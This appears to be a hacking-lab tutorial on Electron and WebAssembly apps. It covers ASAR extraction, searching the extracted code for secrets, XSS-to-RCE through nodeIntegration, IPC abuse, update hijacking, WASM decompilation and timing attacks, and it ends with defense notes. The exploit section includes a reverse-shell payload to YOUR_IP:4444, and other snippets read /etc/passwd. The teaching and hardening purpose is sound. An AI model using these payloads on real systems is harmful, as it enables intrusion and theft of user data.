# WebAssembly & Electron App Hacking — Lab

## Overview

Modern apps are increasingly built with Electron (Slack, Discord, VS Code, Signal) or run WebAssembly in the browser. Both have unique attack surfaces. All labs against **your own apps**.

---

## 1. Electron App Basics

Electron = Chromium + Node.js. Every Electron app bundles a full browser engine with Node.js API access to the filesystem, network, and OS.

### Find Electron apps

```bash
# Common locations
ls /usr/share/*.AppImage
ls /opt/*
which slack discord code signal
```

### Examine an Electron app

```bash
# AppImage is just a filesystem
./discord.AppImage --appimage-extract
ls squashfs-root/

# Packaged Electron app
ls /opt/discord/resources/
ls /opt/discord/resources/app.asar
```

---

## 2. ASAR Extraction

Electron apps bundle their code in `.asar` archives.

### Install asar tools

```bash
npm install -g @electron/asar
```

### Extract an app

```bash
# Extract the app
asar extract /opt/discord/resources/app.asar ./discord-source
ls ./discord-source/

# Or list contents without extracting
asar list /opt/discord/resources/app.asar | head -30
```

### Browse the source code

```bash
# All JavaScript is in plaintext (or minified)
cat ./discord-source/dist/main.js | head -50

# Look for:
# - API keys
# - Internal endpoints
# - Electron IPC handlers
# - Update URLs
# - Hardcoded tokens

grep -r "token\|api_key\|secret\|password\|https\?://" ./discord-source/ 2>/dev/null | head -20
```

---

## 3. Electron Security Flaws

### Node integration enabled

If `nodeIntegration: true` is set in the BrowserWindow, JavaScript in the renderer can access Node.js APIs:

```javascript
// From the renderer (web page loaded in the app)
require('child_process').exec('calc.exe')
require('fs').readFileSync('/etc/passwd', 'utf8')
```

### contextIsolation disabled

```javascript
// If contextIsolation: false, the renderer has full Node access
// Combined with a vulnerable preload script, XSS becomes RCE

// Vulnerable preload.js
const { ipcRenderer } = require('electron')
window.sendMessage = (msg) => ipcRenderer.send('message', msg)

// If an attacker can call window.sendMessage with a crafted payload
// they can trigger IPC handlers on the main process
```

### Test an Electron app for XSS → RCE

```bash
# Create an HTML page that exploits the app
cat > exploit.html << 'EOF'
<html><body>
<script>
// If nodeIntegration is true:
try {
    const { exec } = require('child_process')
    exec('bash -c "bash -i >& /dev/tcp/YOUR_IP/4444 0>&1"')
} catch(e) {
    // Try preload bridge abuse
    if (window.sendMessage) {
        window.sendMessage({type: 'shell', command: 'id'})
    }
}
</script>
</body></html>
EOF

# Serve it and make the Electron app load it
python3 -m http.server 9999
# Open in Electron app: file:///path/to/exploit.html? or http://YOUR_IP:9999/exploit.html
```

---

## 4. Electron IPC Abuse

Electron apps use IPC (Inter-Process Communication) between renderer and main process. If a handler is exposed without validation, the renderer can call arbitrary commands.

### Find IPC handlers

```bash
grep -r "ipcMain.on\|ipcMain.handle" ./discord-source/ 2>/dev/null
grep -r "ipcRenderer" ./discord-source/ 2>/dev/null
```

### Example vulnerable IPC

```javascript
// In main.js (vulnerable)
ipcMain.on('execute-command', (event, command) => {
    const result = require('child_process').execSync(command)
    event.reply('command-result', result.toString())
})
```

### Exploit from renderer

```javascript
// From the Electron app's renderer
const { ipcRenderer } = require('electron')
ipcRenderer.send('execute-command', 'cat /etc/passwd')
ipcRenderer.on('command-result', (event, data) => {
    console.log(data)  // Leaked file contents
})
```

If no `require` access, try via preload bridge:

```javascript
// If the app exposes a bridge:
window.electronAPI.executeCommand('cat /etc/passwd')
```

---

## 5. Electron Update Hijacking

Electron apps auto-update. If the update URL is HTTP (no HTTPS) or the update server is compromised:

```bash
# Find update URLs
grep -r "updateUrl\|updateURL\|autoUpdater" ./discord-source/ 2>/dev/null

# Man-in-the-middle the update response
# Replace with a malicious .asar containing a backdoor
```

---

## 6. WebAssembly (WASM) Reversing

WASM binaries are compiled from C/C++/Rust and run in the browser at near-native speed. They're often used for crypto, DRM, games.

### Load WASM in browser

```javascript
// In browser dev console
fetch('app.wasm').then(r => r.arrayBuffer()).then(bytes =>
    WebAssembly.instantiate(bytes, {})
).then(results => {
    console.log(results.instance.exports)
})
```

### Decompile WASM to readable code

```bash
# Install wasm-decompile
pip install wasm-decompile
wasm-decompile app.wasm -o decompiled/

# Or use wasm2c (convert to C)
wasm2c app.wasm -o app.c

# Online: https://webassembly.github.io/wabt/demo/wasm2wat/
```

### WASM strings extraction

```bash
# Extract hardcoded strings
strings app.wasm | grep -E "api_key|secret|token|https?://" | head -20

# Or use wasm-objdump
wasm-objdump -x app.wasm | grep -A5 "name"

# Look for embedded data sections
wasm-objdump -s app.wasm | grep -E "data|memory"
```

### WASM debugging

```bash
# Convert to text format (WAT)
wasm2wat app.wasm -o app.wat
cat app.wat

# WAT = WebAssembly Text Format (human-readable assembly)
# Look for exported functions, imported functions, memory accesses
```

---

## 7. WASM Side-Channel Attacks

WASM execution timing can leak secrets.

```javascript
// Timing attack on WASM crypto function
async function timingAttack() {
    const response = await fetch('crypto.wasm')
    const bytes = await response.arrayBuffer()
    const { instance } = await WebAssembly.instantiate(bytes, {})
    
    const func = instance.exports.check_password
    const password = "test"
    
    const start = performance.now()
    func(password)
    const elapsed = performance.now() - start
    
    // Longer time = more correct characters matched
    console.log(`Password '${password}': ${elapsed}ms`)
}
```

---

## 8. Full Lab Script

```bash
#!/bin/bash
# WASM & Electron hacking lab

APP_PATH=$1
if [ -z "$APP_PATH" ]; then
    echo "Usage: $0 PATH_TO_ELECTRON_APP"
    echo "Example: $0 /opt/discord/resources/app.asar"
    echo ""
    echo "WASM mode: $0 app.wasm"
    exit 1
fi

echo "========================================="
echo "WASM & Electron Hacking Lab"
echo "Target: $APP_PATH"
echo "========================================="

# Check if it's WASM or Electron
FILE_TYPE=$(file "$APP_PATH")

if echo "$FILE_TYPE" | grep -q "WebAssembly"; then
    echo ""
    echo "[1] WASM Module Detected"
    echo ""
    echo "[2] Converting to WAT..."
    wasm2wat "$APP_PATH" -o /tmp/app.wat 2>/dev/null && echo "  /tmp/app.wat created" || echo "  Install wabt: sudo apt install wabt"
    
    echo ""
    echo "[3] Extracting strings..."
    strings "$APP_PATH" | grep -E ".{4,}" | head -20
    
    echo ""
    echo "[4] Exported functions:"
    wasm-objdump -x "$APP_PATH" 2>/dev/null | grep -E "Export|Function|Memory"
    
else
    echo ""
    echo "[1] Electron ASAR Detected"
    echo ""
    echo "[2] Extracting..."
    asar extract "$APP_PATH" /tmp/app-source 2>/dev/null && echo "  Extracted to /tmp/app-source"
    
    echo ""
    echo "[3] Entry point:"
    cat /tmp/app-source/package.json 2>/dev/null | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('main','N/A'))" 2>/dev/null
    
    echo ""
    echo "[4] Searching for secrets..."
    grep -r "token\|api_key\|password\|secret" /tmp/app-source/ 2>/dev/null | grep -v "node_modules" | head -20
    
    echo ""
    echo "[5] IPC handlers:"
    grep -r "ipcMain" /tmp/app-source/ 2>/dev/null | grep -v "node_modules" | head -20
    
    echo ""
    echo "[6] nodeIntegration check:"
    grep -r "nodeIntegration\|contextIsolation\|preload" /tmp/app-source/ 2>/dev/null | grep -v "node_modules" | head -10
fi

echo ""
echo "[+] Lab complete."
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `@electron/asar` | ASAR extraction and packing |
| `wasm2wat` / `wasm2c` | WASM to readable format |
| `wasm-objdump` | WASM binary inspection |
| `wasm-decompile` | Decompile WASM to high-level |
| `strings` | Extract strings from binary |
| `grep` | Search for secrets in source |

---

## Defense Notes

- **Always set `nodeIntegration: false`** and `contextIsolation: true` in Electron
- **Validate IPC messages** on the main process — never trust the renderer
- **Use `contextBridge`** to expose only specific APIs
- **Enable `sandbox: true`** on the renderer process
- **Sign your ASAR** — prevents tampering
- **WASM is not obfuscation** — treat it as readable source
- After this lab: check your Slack/Discord/VS Code for these security settings
